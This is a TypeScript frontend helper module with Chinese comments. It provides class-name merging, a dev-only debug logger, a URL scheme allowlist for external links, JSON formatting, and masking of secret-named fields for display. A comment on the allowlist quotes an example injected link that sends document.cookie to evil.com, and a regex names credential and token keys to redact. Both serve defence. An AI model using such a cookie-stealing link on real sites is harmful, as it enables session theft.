import { type ClassValue, clsx } from 'clsx'
import { twMerge } from 'tailwind-merge'

/** Shadcn 通用类名合并器：clsx + tailwind-merge */
export function cn(...inputs: ClassValue[]) {
  return twMerge(clsx(inputs))
}

// 给 `} catch { devNoop('xxx', e) }` 用的有名空操作：dev 下打 debug 便于定位被吞的异常，prod 下完全沉默
export function devNoop(_label: string, ..._args: unknown[]): void {
  if (import.meta.env?.DEV) {
    console.debug(`[devNoop] ${_label}`, ..._args) // xt-pattern: XP-012
  }
}

// R37-01：URL scheme 白名单校验。用于动态渲染的 <a href={外部数据}>。
//
// 攻击场景：news / RSS 上游若被注入 `javascript:fetch('https://evil.com/'+document.cookie)`，
// 落库后传到前端，用户点击外链按钮即在本应用 origin 内执行 JS — 可窃取 session / 下伪造单。
// 深度防御层：渲染前由前端再做一次 scheme 白名单（http/https/mailto/tel），任何不在白名单
// 的 URL（含相对路径、javascript:、data:、vbscript:、file: 等）都返回 undefined，调用方应据此
// 退化为不渲染 <a> 或 disable click。
//
// 注意：不接受相对路径（"./foo"）—— 业务上 news 外链都应是绝对 URL；相对路径若混进来反而提示
// 数据上游异常。如有需要相对路径，调用方在白名单前另行处理。
const SAFE_URL_SCHEMES = new Set(['http:', 'https:', 'mailto:', 'tel:'])

export function safeHref(url: string | null | undefined): string | undefined {
  if (!url || typeof url !== 'string') return undefined
  const trimmed = url.trim()
  if (!trimmed) return undefined
  // URL.parse 浏览器支持差，URL 构造抛出对 javascript:/data: 反而宽容（认为是合法 URL）。
  // 因此显式取 protocol 比 try/catch new URL 更可靠 — 不依赖 base 也不解析路径。
  let parsed: URL
  try {
    parsed = new URL(trimmed)
  } catch {
    return undefined
  }
  if (!SAFE_URL_SCHEMES.has(parsed.protocol)) return undefined
  return parsed.href
}

/**
 * JSON 美化序列化：null/undefined 返回空串；序列化失败回退到 String(v)。
 * （原消费方 ApprovalCard / DecisionTrace / ToolCall / PromptHistory 已于
 *  2026-09-23 随冗余专项 RD-1002/RD-1003 死岛退役删除；本函数暂无生产消费方，
 *  保留供后续 AI 原语复用，退役与否另行裁决。）
 */
export function formatJson(v: unknown): string {
  if (v === undefined || v === null) return ''
  try {
    return JSON.stringify(v, null, 2)
  } catch {
    return String(v)
  }
}

// [M-004] 工具调用参数/结果的展示脱敏: 键名命中敏感模式时把字符串值打码,
// 防止账户/凭证/持仓成本在 chip title / 展开区明文直出.
const SENSITIVE_KEY_RE = /(api[_-]?key|token|secret|password|passwd|credential|authorization|auth_token|access_key)/i

function maskString(s: string): string {
  if (s.length <= 4) return '****'
  return `${s.slice(0, 2)}****${s.slice(-2)}`
}

/** 深拷贝 + 敏感键值打码 (纯展示用, 不得用于回传后端). 循环引用按原样保留 (交给 formatJson 兜底). */
export function maskSensitive(value: unknown): unknown {
  const seen = new WeakSet<object>()
  const walk = (v: unknown): unknown => {
    if (Array.isArray(v)) {
      if (seen.has(v)) return v
      seen.add(v)
      return v.map(walk)
    }
    if (v && typeof v === 'object') {
      if (seen.has(v)) return v
      seen.add(v)
      const out: Record<string, unknown> = {}
      for (const [k, item] of Object.entries(v as Record<string, unknown>)) {
        out[k] =
          typeof item === 'string' && SENSITIVE_KEY_RE.test(k) ? maskString(item) : walk(item)
      }
      return out
    }
    return v
  }
  return walk(value)
}
